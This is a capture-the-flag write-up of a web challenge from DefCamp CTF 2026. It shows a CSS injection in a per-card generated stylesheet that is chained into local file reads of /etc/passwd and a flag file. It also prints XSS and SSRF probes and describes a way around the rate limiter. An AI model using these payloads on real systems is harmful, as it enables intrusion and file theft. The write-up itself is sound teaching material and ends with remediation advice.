# AIscrimination — DefCamp CTF 2026

| | |
|---|---|
| **Event** | DefCamp CTF 2026 |
| **Category** | Web |
| **Difficulty** | Easy |
| **Points** | 50 |
| **Author (solve)** | L0v3l4c3 |
| **Flag** | `CTF{5bb9cb8b8ff43e243fe85…}` (redacted) |

---

## TL;DR

AIscrimination is a satirical "human verification" feed. Each submission gets an
"inclusion card" styled by a **per-card CSS file generated server-side** from the
user-supplied `statement` field.

`statement` is dropped into a CSS `content:` string **without escaping quotes or
braces**, so you can break out of the rule and inject arbitrary CSS, including
`@import`.

- `@import url("http://...")` looks like SSRF but is a **decoy** — the server
  never makes a network call (proven by response timing).
- The real sink is CSS's *other* form, `@import "path";`, which the backend
  resolves as a **local file read**.

Chain: leak `/etc/passwd` → find the `ctf` user → `@import "/home/ctf/flag.txt";`
→ flag renders on the card.

> **Vulnerability:** CSS injection (improper output encoding, CWE-79-adjacent) →
> Local File Inclusion (CWE-98).

---

## Recon

The app exposes:

| Route | Purpose |
|---|---|
| `/` | Feed (editorial posts + community submissions) |
| `/join` (POST) | Submit `display_name`, `comment`, `statement` |
| `/people/<id>` | A card's profile page |
| `/assets/cards/<id>/identity.css` | Per-card generated stylesheet |
| `/comments/community:<id>` (POST) | Comment on a card |
| `/policy` | "Human verification policy" page |
| `/posts/<slug>` | Fixed editorial posts |

Every card links its own generated stylesheet:

```html
<link rel="stylesheet" href="/assets/cards/<id>/identity.css">
```

…which embeds `statement` verbatim inside a pseudo-element:

```css
.identity-card::after {
  content: "<statement goes here>";
  display: block;
  color: #d9d4ff;
}
```

The server trusts `statement` enough to write it into a generated CSS file —
that's the injection candidate.

### Template probes echo straight back

Template-engine probes in all three fields came back **unevaluated**:

```
{{7*7}} | ${7*7} | #{7*7} | <%= 7*7 %>   ->   {{7*7}} | ${7*7} | #{7*7} | <%= 7*7 %>
```

No template engine sits behind any field.

### The page body is HTML-escaped

```
<script>alert(1)</script>
<img src=x onerror=alert(2)>
```

`comment` and `statement` are HTML-escaped (`&lt;script&gt;…`) everywhere they
hit the page body, and `/comments/...` does the same. No reflected/stored XSS.

### The `@import url()` SSRF is a decoy

Breaking out of the `content:` string confirmed real CSS injection. Submitting
this `statement`:

```
x"; } @import url("http://example.com/"); .d{content:"
```

renders in the generated CSS as:

```css
content: "x"; } @import url("http://example.com/"); .d{content:"";
```

So the break-out works — everything after the `content:` string is
attacker-controlled CSS. The obvious next step is SSRF — point
`url()` at `127.0.0.1` (many ports), cloud metadata, or other cards' CSS. Every
attempt returned the same placeholder:

```css
content: "x"; } /* design fragment unavailable */ .d{content:"";
```

The tell was **timing**: `@import url()` at a non-routable IP (`10.255.255.1`)
should hang for seconds on a real connection attempt — instead `/join` answered
in **~0.5s every time**, regardless of target. The server never opens a socket;
`url()` imports are decorative.

### The "AI classifier" is just a rate limiter

Scripted bursts triggered a themed `429` page:

```html
<div class="eyebrow">LIAR, LIAR, PROMPTS ON FIRE</div>
<h1>You cannot AI your way through this one.</h1>
```

This looks like content-based detection, so time was burned obfuscating
`@import` with CSS hex escapes (`\40 \69mport`) and even trying prompt-injection
strings. None of it changed the blocking. `/policy` spelled out the real
mechanism:

> *"Visitors sending tiny, repetitive, or conspicuously mechanical requests may
> be asked to take five minutes… Long, browser-shaped requests are regarded as
> deeply human."*

It's a cadence/header-based rate limiter, **not** payload analysis. Sending full
browser headers (`User-Agent`, `Accept`, `Accept-Language`) and spacing requests
out made it a non-issue.

---

## Vulnerability — CSS injection → Local File Inclusion

The real hint is buried in the editorial posts. Of the 15 seeded posts, only
*"The Brand Team Reused a Component"* carries a clue, disguised as flavor
comments:

> **Route 404** — *"Paths and URLs are the two things I never understood.
> Luckily, the internet treats every wrong turn like a feature."*
> **Tired SRE** — *"If the renderer can find it, the renderer will include it.
> I hate that sentence."*

CSS supports two distinct `@import` forms:

```css
@import url("http://host/file.css");  /* fetch a remote resource */
@import "relative/or/absolute/path"; /* import a LOCAL stylesheet */
```

Only the first had been tested. The second form is resolved by the server-side
"fragment" builder as a local file read — **no allowlist, no traversal
protection, no file-type restriction**. The "renderer" the editorial post warned
about is exactly this builder: confirmed LFI.

---

## Exploitation

### Step 1 — Leak `/etc/passwd`

Submit, in `statement`, the local-path form pointed at a file present on almost
any Linux box:

```
x"; } @import "/etc/passwd"; .d{content:"
```

Open the card `/people/<id>` **in a real browser** — `curl` only shows raw CSS
and hides the effect. The file contents render as the card's visible text:

```
root:x:0:0:root:/root:/bin/bash
...
ctf:x:1000:1000::/home/nonexistent:/usr/sbin/nologin:/bin/sh
```

There's a `ctf` user — the typical home for a challenge flag.

### Step 2 — Read the flag

```
x"; } @import "/home/ctf/flag.txt"; .d{content:"
```

The flag renders straight onto the card.

### Flag

```
CTF{5bb9cb8b8ff43e243fe85…}   # redacted — solve it yourself ;)
```

---

## Remediation

1. **Never interpolate user input into generated code** (CSS/HTML/SQL/paths)
   without context-aware encoding. Escaping quotes/braces here, or not building
   CSS from free text at all, kills the bug.
2. **Never let user input select a server file path**, directly or indirectly.
   For "visual personalization", map a fixed allowlist of options to fixed, safe
   files.
3. **Encode per output context.** `comment` was HTML-safe but `statement` was
   unsafe in the CSS context where it was actually used — protecting one sink
   isn't enough.
4. **Least privilege.** The flag should never be readable by the same
   user/process that serves the app; sandboxing would have limited the impact
   even after injection.
5. **Rate limiting isn't a fix.** The "AI detected" wall slows automation but
   doesn't stop careful manual exploitation.

---

## Takeaways

- **Test whether a mechanism actually does what it claims before grinding on
  it.** One timing check would have killed the SSRF theory in minutes instead of
  being the biggest time sink.
- **Read the "flavor" content.** The decisive hint was two throwaway lines in one
  of fifteen joke posts.
- **Know your sink's full syntax.** `@import url()` vs `@import "path"` was the
  whole challenge — same keyword, completely different behavior.
- **Decoys are part of the design.** SSRF, SSTI, XSS, and the fake AI classifier
  were all deliberate noise around a single real bug.
